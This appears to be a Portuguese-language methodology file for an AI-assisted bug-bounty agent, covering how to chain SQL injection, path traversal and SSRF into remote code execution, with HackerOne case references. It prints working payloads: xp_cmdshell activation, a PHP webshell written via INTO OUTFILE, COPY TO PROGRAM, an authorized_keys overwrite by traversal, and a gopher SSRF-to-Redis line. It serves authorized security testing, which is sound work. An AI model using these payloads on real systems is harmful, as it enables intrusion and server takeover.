---
title: RCE — Cadeias a partir de SQLi, traversal e SSRF
tags: [rce, sqli, xp_cmdshell, into-outfile, copy-program, path-traversal, ssrf, chain, pre-auth]
upstream: hexbrainai.com (HackerOne #816254 QIWI, #816086 QIWI, #1104120 QIWI, #816560 QIWI, #1842674 Krisp, #733072 GitLab, #713900 QIWI, #591295 Twitter, #536130 Mail.ru)
---

# RCE — cadeias a partir de SQLi, traversal e SSRF

> RCE raramente é um salto único: é a **ponta** de uma cadeia. SQLi que escreve
> arquivo ou executa comando, traversal que escreve em webroot, SSRF que alcança
> um serviço interno com RCE, leitura de arquivo que vira credencial. O impacto
> sobe quando a cadeia chega a execução.

## Quando usar

- Você já tem SQLi, path traversal ou SSRF (`hunt-sqli`, `hunt-lfi`, `hunt-ssrf`)
  e quer escalar para RCE.
- O banco/serviço interno permite execução (MSSQL `xp_cmdshell`, MySQL
  `INTO OUTFILE`, PostgreSQL `COPY ... PROGRAM`).
- O traversal permite **escrever** em diretório interpretado.

## 1. SQLi → RCE

QIWI #816254/#816086/#1104120/#816560: SQL injection em várias operações
(`TScenObject`, `TCertObject`, `TAktifBankObject.GetOrder`) levava a RCE — o SQL
Server permitia execução de comando (provável `xp_cmdshell`/stacked).

Por banco:

```sql
-- MSSQL: habilitar e executar
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- MySQL: escrever webshell no webroot
SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/s.php';
-- (requer FILE priv e secure_file_priv permitindo o path)

-- PostgreSQL: execução de comando
COPY (SELECT '') TO PROGRAM 'id > /tmp/rce93471';
```

Krisp #1842674: **SQLi + desserialização insegura** → RCE. A SQLi virava
injeção de objeto que o backend desserializava.

## 2. Path traversal → escrita em webroot

GitLab #733072: traversal na **package registry API** escrevia qualquer arquivo
com permissão do usuário `git`. Escrevendo em `.ssh/authorized_keys` → SSH → RCE.

```http
PUT /api/v4/projects/1/packages/generic/x/1/..%2f..%2f..%2f.ssh%2fauthorized_keys
```

Padrão: traversal de **escrita** (não só leitura) permite:

- sobrescrever `authorized_keys` → SSH;
- escrever `.php`/`.jsp` no webroot → webshell (ver `rce-file-upload-webshell`);
- sobrescrever config/cron/systemd → execução.

## 3. SSRF → RCE

QIWI #713900: SSRF em `jira.tochka.com` → RCE em `confluence.bank24.int`
(serviço interno vulnerável). SSRF vira RCE quando alcança:

- Redis/Memcached (gravar payload/cron);
- serviços internos com RCE conhecido (Jenkins, Solr, Flink, K8s);
- metadata cloud → credenciais → execução (ver `cloud-iam-deep`).

```bash
# SSRF para Redis (gopher) grava webshell/cron
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html%0d%0a...
```

Ver `hunt-ssrf` para o método de SSRF; esta skill cobre a **escalada**.

## 4. Leitura de arquivo → credencial → RCE

Twitter/Pulse #591295: leitura pré-auth de arquivos (`/etc/passwd`,
`/data/runtime/.../data.mdb`) → hashes/segredos → login admin → command
injection pós-auth = **RCE pré-auth**. Mail.ru #536130: path traversal + SSTI →
RCE.

Padrão: LFI/traversal que lê **config com credencial** abre a porta para o
painel, e o painel tem RCE (Jenkins/console). Encadeie leitura → auth → execução.

## 5. Montar a cadeia (mapa)

| Primeiro achado | Próximo passo | RCE quando... |
|---|---|---|
| SQLi | `xp_cmdshell`/`OUTFILE`/`COPY PROGRAM` | o DB permite execução/escrita |
| Path traversal (leitura) | ler config/credencial | credencial dá acesso a painel com exec |
| Path traversal (escrita) | escrever webshell/`authorized_keys` | arquivo é interpretado/servido |
| SSRF | alcançar Redis/Jenkins/K8s interno | serviço interno executa |
| LFI | log poisoning / `phar://` | wrapper deserializa/executa |

## 6. Provar o elo final

A cadeia só é RCE se o **último elo executar**. Prove com `id`/OOB:

- MSSQL: `EXEC xp_cmdshell 'whoami'` → saída no erro/resposta;
- MySQL: escrever `<?php echo 93471;?>` e acessar (saída = prova);
- traversal: escrever `authorized_keys` e logar, ou webshell `?c=id`;
- SSRF→Redis: gravar cron que faz callback.

## Evidência mínima (`record_finding`)

- `chain`: cada elo com a requisição (SQLi → exec; traversal → arquivo; SSRF →
  serviço).
- `evidence`: saída de `id`/`whoami` no elo final, ou callback.
- `control_evidence`: o elo inicial **sem** a escalada (ex.: SQLi que só lê dado),
  provando que a escalada veio da execução.
- `impact`: usuário/host do processo final.

## Cobertura (`record_coverage`)

- `elo-inicial` — SQLi/traversal/SSRF/LFI?
- `primitivo` — execução no DB / escrita de arquivo / serviço interno?
- `elo-final` — `id`/webshell/cron confirmado?
- `contexto` — usuário/host.

## Falsos positivos e kill signals

- SQLi que só lê dados (sem execução/escrita) → não é RCE.
- `INTO OUTFILE` bloqueado por `secure_file_priv`/sem `FILE`.
- `xp_cmdshell` desabilitado (sem `sysadmin`).
- Traversal de **leitura** sem caminho de escrita → não é RCE (é LFI).
- SSRF que não alcança serviço com execução → SSRF, não RCE.
- Escrita em diretório **não servido** → impacto limitado.

## Orçamento e parada

- Prove o elo inicial primeiro; só escale se ele for real.
- O elo final (`id`) é obrigatório para chamar de RCE; sem ele, registre o
  primitivo e a hipótese.
- Não habilite `xp_cmdshell` em produção de terceiros sem autorização; use o
  mínimo para provar.
